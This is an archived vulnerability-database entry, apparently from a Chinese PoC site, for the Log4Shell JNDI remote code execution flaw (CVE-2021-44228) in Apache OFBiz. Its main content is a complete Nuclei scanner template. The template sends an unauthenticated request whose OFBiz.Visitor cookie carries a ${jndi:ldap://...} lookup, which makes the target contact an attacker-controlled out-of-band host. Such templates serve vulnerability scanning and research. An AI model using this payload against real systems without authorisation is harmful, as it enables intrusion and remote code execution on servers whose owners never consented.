---
title: 'apache-ofbiz-log4j-rce: Apache OFBiz - JNDI Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: apache-ofbiz-log4j
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/qvVwEou412jpPfRh5J4uFoHHIggo7gONBvrR3b-ql1rtuOZMnABCc8AQ-IO48fVvZaBRBHu82GLQtk4Ko-Qf5fFnwcGPKcWLWZ8n_us4t4tBGmRJdophqHiziDka8A
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://www.acunetix.com/vulnerabilities/web/apache-log4j2-jndi-remote-code-execution/
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://www.fastly.com/blog/digging-deeper-into-log4shell-0day-rce-exploit-found-in-log4j
---

# apache-ofbiz-log4j-rce: Apache OFBiz - JNDI Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qvVwEou412jpPfRh5J4uFoHHIggo7gONBvrR3b-ql1rtuOZMnABCc8AQ-IO48fVvZaBRBHu82GLQtk4Ko-Qf5fFnwcGPKcWLWZ8n_us4t4tBGmRJdophqHiziDka8A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：apache-ofbiz-log4j
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache OFBiz is affected by a remote code execution vulnerability in the bundled Apache Log4j logging library. Apache Log4j is vulnerable due to insufficient protections on message lookup substitutions when dealing with user controlled input. A remote, unauthenticated attacker can exploit this, via a web request, to execute arbitrary code with the permission level of the running Java process.

## PoC

```yaml
id: apache-ofbiz-log4j-rce

info:
  name: Apache OFBiz - JNDI Remote Code Execution (Apache Log4j)
  author: pdteam
  severity: critical
  description: |
    Apache OFBiz is affected by a remote code execution vulnerability in the bundled Apache Log4j logging library. Apache Log4j is vulnerable due to insufficient protections on message lookup substitutions when dealing with user controlled input. A remote, unauthenticated attacker can exploit this, via a web request, to execute arbitrary code with the permission level of the running Java process.
  remediation: Upgrade to Apache OFBiz version 8.12.03 or later.
  reference:
    - https://issues.apache.org/jira/browse/OFBIZ-12449
    - https://ofbiz.apache.org/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-95
    cpe: cpe:2.3:a:apache:ofbiz:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.html:"Apache OFBiz"
    product: ofbiz
    vendor: apache
  tags: cve,cve2021,ofbiz,oast,log4j,rce,apache,jndi,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        GET /webtools/control/main HTTP/1.1
        Host: {{Hostname}}
        Cookie: OFBiz.Visitor=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.cookie.{{interactsh-url}}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100870d7fbbd76720673f5ec4a8a501e4f0dbfdd4ecea25ac7ccb32eff99c5079cf02206b762570e8707e7456e8faa2a7460fa7afa928407e09e9ebaf919a36ffde41dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-ofbiz-log4j-rce-apache-ofbiz-jndi-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_apache-ofbiz-log4j-rce-apache-ofbiz-jndi-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://www.acunetix.com/vulnerabilities/web/apache-log4j2-jndi-remote-code-execution/
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://www.fastly.com/blog/digging-deeper-into-log4shell-0day-rce-exploit-found-in-log4j
